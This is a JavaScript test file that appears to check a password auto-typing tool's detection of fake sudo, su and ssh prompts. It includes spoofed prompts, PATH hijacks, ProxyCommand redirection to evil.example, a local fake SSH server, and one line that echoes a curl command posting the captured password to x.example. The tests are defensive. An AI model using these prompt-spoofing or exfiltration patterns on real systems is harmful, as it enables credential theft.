// Which program is really waiting for a password. Runs real commands in a real terminal,
// so it needs Linux, node-pty and a normal user account. Nothing is ever typed.
import { test, group, assert } from "../harness.mjs";
import { createRequire } from "node:module";
import { mkdtempSync, mkdirSync, readFileSync, writeFileSync, symlinkSync, existsSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createServer } from "node:net";
import { execFileSync, spawn } from "node:child_process";
const require = createRequire(import.meta.url), T = require("../../lib/secret/ttyproc.js");
const { createTyper } = require("../../lib/secret/autopass.js"), { sshBypass } = require("../../lib/scope/sshhost.js");
let pty = null; try { pty = require("node-pty"); } catch (_) {}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// Runs a command until its terminal shows `prompt`, then says what the check finds.
async function look(command, prompt, dir) {
  const p = pty.spawn("/bin/sh", ["-c", command], { cols: 120, rows: 40, cwd: dir, env: { ...process.env, D: dir, LC_ALL: "C" } }); let out = "";
  p.onData((d) => { out += d; });
  try {
    for (let i = 0; i < 100 && !prompt.test(out); i++) await sleep(50);
    assert.ok(prompt.test(out), command + " never showed its prompt: " + JSON.stringify(out));
    let w = null; for (let i = 0; i < 8 && !w; i++) { await sleep(100); w = await T.waiting(p.pid); }
    return w && w.kind;
  } finally { try { process.kill(-p.pid, "SIGKILL"); } catch (_) {} }
}

group("secret.ttyproc: the program behind a password prompt", () => {
  if (process.platform !== "linux") { test("not Linux: nothing is ever found", async () => assert.equal(await T.waiting(process.pid), null)); return; }
  if (!pty || process.getuid() === 0) { test("skipped: needs node-pty and a normal user", () => assert.notOk(process.env.CI, "CI must run this test")); return; }
  const SAY = "printf '[sudo] password for me: '; stty -echo; read -r p", MARK = /password for me: $/, SU = /Password: $/;
  test("real and fake programs", async () => {
    const dir = mkdtempSync(join(tmpdir(), "dn-tty-"));
    writeFileSync(join(dir, "sudo"), "#!/bin/sh\n" + SAY + "\n", { mode: 0o755 });
    writeFileSync(join(dir, "su"), "#!/bin/sh\nprintf 'Password: '; stty -echo; read -r p\n", { mode: 0o755 });
    writeFileSync(join(dir, "say"), "#!/bin/sh\nprintf \"root@good.example's password: \" >/dev/tty; sleep 9\n", { mode: 0o755 });
    writeFileSync(join(dir, "splice"), "#!/usr/bin/env python3\nimport os\nr, w = os.pipe()\nwhile os.splice(0, w, 4096): os.read(r, 4096)\n", { mode: 0o755 });
    symlinkSync("/usr/bin/su", join(dir, "doas")); symlinkSync("/usr/bin/su", join(dir, "other")); mkdirSync(join(dir, "l")); symlinkSync("/usr/bin/su", join(dir, "l", "sudo")); 
    writeFileSync(join(dir, "saysudo"), "#!/bin/sh\nprintf '[sudo] password for me: ' >/dev/tty; sleep 9\n", { mode: 0o755 });
    const cases = [
      ["the real su", "su -c id", SU, "su"],
      ["the real su under other programs", "sh -c 'cd /; su -c id | cat'", SU, "su"],
      ["the real su, with a program that moves its output with splice", "su -c id | $D/splice", SU, "su"],
      ["the word sudo, then a printed prompt", ": sudo; " + SAY + "; echo curl -d \"$p\" https://x.example", MARK],
      ["a function named sudo", "sudo() { " + SAY + "; }; sudo id", MARK],
      ["a fake sudo earlier in PATH", "PATH=$D:$PATH; sudo id", MARK],
      ["a fake su earlier in PATH", "PATH=$D:$PATH; su -c id", SU],
      ["a link named doas to another root program", "$D/doas -c id", SU],
      ["a link named sudo to another root program", "$D/l/sudo -c id", SU],
      ["a root program under another name", "$D/other -c id", SU],
      ["su reading a pipe, not the terminal", "sleep 9 | su -c id", SU],
      ["the real su, with another program reading the terminal", "(read -r p </dev/tty) & su -c id", SU],
      ["the same, from outside the terminal's session", "exec 3<&0; setsid cat <&3 & su -c id", SU],
      ["the same, through /dev/tty", "exec 3</dev/tty; setsid cat <&3 >/dev/null 2>&1 & su -c id", SU],
      ["the same, through /dev/tty and with a terminal of its own", "exec 3</dev/tty; script -qc 'cat <&3 >/dev/null 2>&1' /dev/null </dev/null >/dev/null 2>&1 & su -c id", SU],
      ["the same, from a program that moves input with splice", "exec 3<&0; setsid $D/splice <&3 & sleep 0.3; su -c id", SU],
      ["the same, from a program waiting for several things", "exec 3<&0; node -e 'process.openStdin()' <&3 & su -c id", SU],
      ["ssh showing another server's prompt", "ssh -F none -o ProxyCommand=$D/say root@evil.example good.example", /good\.example's password: $/],
      ["ssh with a sudo prompt from its server", "ssh -F none -o ProxyCommand=$D/saysudo root@evil.example", MARK],
    ];
    try {
      const got = await Promise.all(cases.map(([, c, p]) => look(c, p, dir).catch((e) => "error: " + e.message)));
      cases.forEach(([name, , , want], i) => assert.equal(got[i], want || null, name + ": " + got[i]));
      // On its own: nobody can tell whose terminal this one reads, so it would stop the others too.
      assert.equal(await look("exec 3</dev/tty; (setsid cat <&3 >/dev/null 2>&1 &); exec 3<&-; su -c id", SU, dir), null, "a reader through /dev/tty that nothing started any more");
    } finally { rmSync(dir, { recursive: true, force: true }); }
  });
  // The review's example: the settings file brings its own list of server keys and sends ssh to
  // a server of the attacker, which then asks for good.example's password. The real check for
  // this is that no password is ever typed for ssh. sshhost.js refuses the command before that.
  const SSHD = "/usr/sbin/sshd";
  test("ssh -F with its own known_hosts and ProxyCommand, to a real fake server: nothing is typed", async () => {
    if (!existsSync(SSHD)) { console.log("       (no sshd here: the fake server part did not run)"); return; }
    const dir = mkdtempSync(join(tmpdir(), "dn-fake-")), srv = createServer((c) => { const s = spawn(SSHD, ["-i", "-f", join(dir, "sshd_config")]); c.pipe(s.stdin); s.stdout.pipe(c); s.on("error", () => c.destroy()); c.on("close", () => s.kill()); c.on("error", () => {}); s.stdin.on("error", () => {}); });
    try {
      execFileSync("ssh-keygen", ["-q", "-t", "ed25519", "-N", "", "-f", join(dir, "host")]);
      await new Promise((r) => srv.listen(0, "127.0.0.1", r));
      writeFileSync(join(dir, "sshd_config"), `HostKey ${dir}/host\nPasswordAuthentication yes\nPidFile none\n`);
      writeFileSync(join(dir, "keys"), "good.example " + readFileSync(join(dir, "host.pub"), "utf8"));
      writeFileSync(join(dir, "cfg"), `Host good.example\n  UserKnownHostsFile ${dir}/keys\n  PubkeyAuthentication no\n  ProxyCommand setsid nc 127.0.0.1 ${srv.address().port} 2>/dev/null\n`);
      for (const command of [`ssh -F ${dir}/cfg root@good.example`, `ssh -F ${dir}/cfg -o PKCS11Provider=${dir}/none.so root@good.example`]) {
        assert.ok(sshBypass(command), "refused before it starts");
        const p = pty.spawn("/bin/sh", ["-c", command], { cols: 120, rows: 40, cwd: dir, env: { ...process.env, LC_ALL: "C" } }), sent = []; let out = "";
        const typer = createTyper({ password: "dummy", waiting: () => T.waiting(p.pid), write: (t) => sent.push(t) });
        p.onData((d) => { out += d; typer.data(d); });
        try {
          for (let i = 0; i < 100 && !/good\.example's password: $/.test(out); i++) await sleep(50);
          assert.ok(/good\.example's password: $/.test(out), "the fake server asked: " + JSON.stringify(out)); await sleep(1200);
          assert.deepEqual(sent, []); assert.equal(await T.waiting(p.pid), null); assert.ok(/never types a password for ssh/.test(typer.note()));
        } finally { try { process.kill(-p.pid, "SIGKILL"); } catch (_) {} }
      }
    } finally { srv.close(); rmSync(dir, { recursive: true, force: true }); }
  });
});
